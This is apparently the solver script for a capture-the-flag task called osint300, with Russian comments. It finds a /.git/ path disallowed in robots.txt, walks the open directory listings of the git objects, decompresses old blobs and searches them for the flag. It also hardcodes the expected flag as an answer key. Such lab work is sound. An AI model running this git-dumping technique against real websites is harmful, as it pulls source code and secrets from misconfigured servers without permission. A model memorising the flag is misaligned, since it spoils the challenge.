#!/usr/bin/env python3
"""Решение osint300: в robots.txt «спрятана» папка /.git/, а листинг папок открыт.
Скачиваем объекты git через листинг, распаковываем (zlib) и ищем секрет в истории —
в старых версиях файлов (blob), которых уже нет на живом сайте.
Запуск: python3 solve/solve.py [адрес сайта]
"""
import re
import sys
import urllib.request
import zlib

EXPECTED = "urfu{git_history_leaks_secrets}"


def get(url):
    with urllib.request.urlopen(url, timeout=10) as r:
        return r.read()


def links(url):
    """Ссылки из страницы-листинга папки (кроме перехода наверх)."""
    html = get(url).decode()
    return [h for h in re.findall(r'href="([^"]+)"', html) if not h.startswith(("/", "?", ".."))]


def solve(base):
    base = base.rstrip("/")
    robots = get(f"{base}/robots.txt").decode()
    if "/.git/" not in robots:
        raise SystemExit("в robots.txt нет /.git/")
    print("robots.txt: Disallow: /.git/", file=sys.stderr)

    objects = f"{base}/.git/objects/"
    found = set()
    blobs = 0
    for prefix in links(objects):
        if not re.fullmatch(r"[0-9a-f]{2}/", prefix):
            continue
        for name in links(objects + prefix):
            raw = zlib.decompress(get(objects + prefix + name))  # объект git: «тип размер\0содержимое»
            kind, _, body = raw.partition(b" ")
            if kind == b"blob":
                blobs += 1
                found.update(re.findall(rb"urfu\{[^}]+\}", body))
    print(f"распаковано blob-объектов: {blobs}, найдено секретов: {len(found)}", file=sys.stderr)
    return found.pop().decode()


if __name__ == "__main__":
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8203"
    flag = solve(base)
    print(flag)
    sys.exit(0 if flag == EXPECTED else 1)
